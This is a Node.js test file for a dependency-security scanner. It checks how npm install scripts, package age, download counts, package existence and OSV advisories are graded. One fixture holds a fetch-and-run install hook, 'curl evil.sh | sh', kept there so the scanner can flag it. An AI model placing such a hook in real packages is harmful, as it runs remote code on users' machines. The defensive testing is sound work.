import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  checkOwnInstallScripts,
  checkDependencyExists,
  checkDependencyPublishAge,
  checkDependencyDownloads,
  checkDependencyInstallScript,
  checkDependencyOsv,
} from '../lib/checks/dependency-checks.js';
import { SEVERITY } from '../lib/severity.js';
import { daysAgoIso } from './helpers.js';

test('checkOwnInstallScripts: INFO when the repo has no install-time scripts', () => {
  assert.equal(checkOwnInstallScripts({ scripts: { build: 'tsc' } }).severity, SEVERITY.INFO);
  assert.equal(checkOwnInstallScripts({}).severity, SEVERITY.INFO);
});

test('checkOwnInstallScripts: RED when postinstall is present - the tool\'s core signal', () => {
  const f = checkOwnInstallScripts({ scripts: { postinstall: 'curl evil.sh | sh' } });
  assert.equal(f.severity, SEVERITY.RED);
  assert.match(f.message, /postinstall: "curl evil\.sh \| sh"/);
});

test('checkOwnInstallScripts: RED and lists every install-time key when several are present', () => {
  const f = checkOwnInstallScripts({
    scripts: { preinstall: 'a', install: 'b', postinstall: 'c', build: 'tsc' },
  });
  assert.equal(f.severity, SEVERITY.RED);
  assert.match(f.message, /preinstall: "a"/);
  assert.match(f.message, /install: "b"/);
  assert.match(f.message, /postinstall: "c"/);
  assert.doesNotMatch(f.message, /build/);
});

test('checkDependencyExists: RED when npm has no such package', () => {
  const f = checkDependencyExists('left-pad-9000', null);
  assert.equal(f.severity, SEVERITY.RED);
});

test('checkDependencyExists: no finding when the package exists', () => {
  assert.equal(checkDependencyExists('left-pad', {}), null);
});

test('checkDependencyPublishAge: INFO when the registry has no publish date', () => {
  const f = checkDependencyPublishAge('foo', { time: {} });
  assert.equal(f.severity, SEVERITY.INFO);
  assert.match(f.message, /unavailable/);
});

test('checkDependencyPublishAge: RED under 7 days old', () => {
  const f = checkDependencyPublishAge('foo', { time: { created: daysAgoIso(1) } });
  assert.equal(f.severity, SEVERITY.RED);
});

test('checkDependencyPublishAge: YELLOW at exactly 7 days (boundary flips here)', () => {
  const f = checkDependencyPublishAge('foo', { time: { created: daysAgoIso(7) } });
  assert.equal(f.severity, SEVERITY.YELLOW);
});

test('checkDependencyPublishAge: INFO at exactly 30 days (boundary flips here)', () => {
  const f = checkDependencyPublishAge('foo', { time: { created: daysAgoIso(30) } });
  assert.equal(f.severity, SEVERITY.INFO);
});

test('checkDependencyDownloads: INFO when stats are unavailable', () => {
  assert.equal(checkDependencyDownloads('foo', null).severity, SEVERITY.INFO);
});

test('checkDependencyDownloads: YELLOW just under the 50/month threshold', () => {
  assert.equal(checkDependencyDownloads('foo', 49).severity, SEVERITY.YELLOW);
});

test('checkDependencyDownloads: INFO at exactly 50/month (boundary flips here)', () => {
  assert.equal(checkDependencyDownloads('foo', 50).severity, SEVERITY.INFO);
});

test('checkDependencyInstallScript: no finding when the dependency has none', () => {
  assert.equal(checkDependencyInstallScript('foo', { scripts: {} }), null);
  assert.equal(checkDependencyInstallScript('foo', undefined), null);
});

test('checkDependencyInstallScript: YELLOW (not RED) - common for native modules', () => {
  const f = checkDependencyInstallScript('foo', { scripts: { postinstall: 'node-gyp rebuild' } });
  assert.equal(f.severity, SEVERITY.YELLOW);
});

test('checkDependencyOsv: no finding with zero advisories', () => {
  assert.equal(checkDependencyOsv('foo', '1.0.0', []), null);
});

test('checkDependencyOsv: RED and lists advisory IDs', () => {
  const f = checkDependencyOsv('foo', '1.0.0', [{ id: 'GHSA-xxxx' }, { id: 'CVE-2024-0001' }]);
  assert.equal(f.severity, SEVERITY.RED);
  assert.match(f.message, /GHSA-xxxx, CVE-2024-0001/);
});
